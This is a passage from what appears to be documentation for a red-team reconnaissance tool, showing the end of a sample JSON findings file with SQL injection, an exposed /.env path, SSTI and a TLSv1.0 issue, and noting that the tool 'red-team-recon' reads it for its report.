  "sqli_result":      { "vulnerable": true, "params": ["username"] },
  "hidden_paths":     [ { "path": "/.env", "status": 200 } ],
  "vuln_findings":    [ { "type": "SSTI", "severity": "Critical" } ],
  "assets":           { "scripts": [], "forms": [], "api_endpoints": [] },
  "ssl_findings":     [ { "issue": "TLSv1.0 enabled", "severity": "High" } ],
  "report_md_path":   "/tmp/webrecon_443_report.md"
}
```

red-team-recon reads this file to populate the **Web Surface Recon** section of its consolidated report.
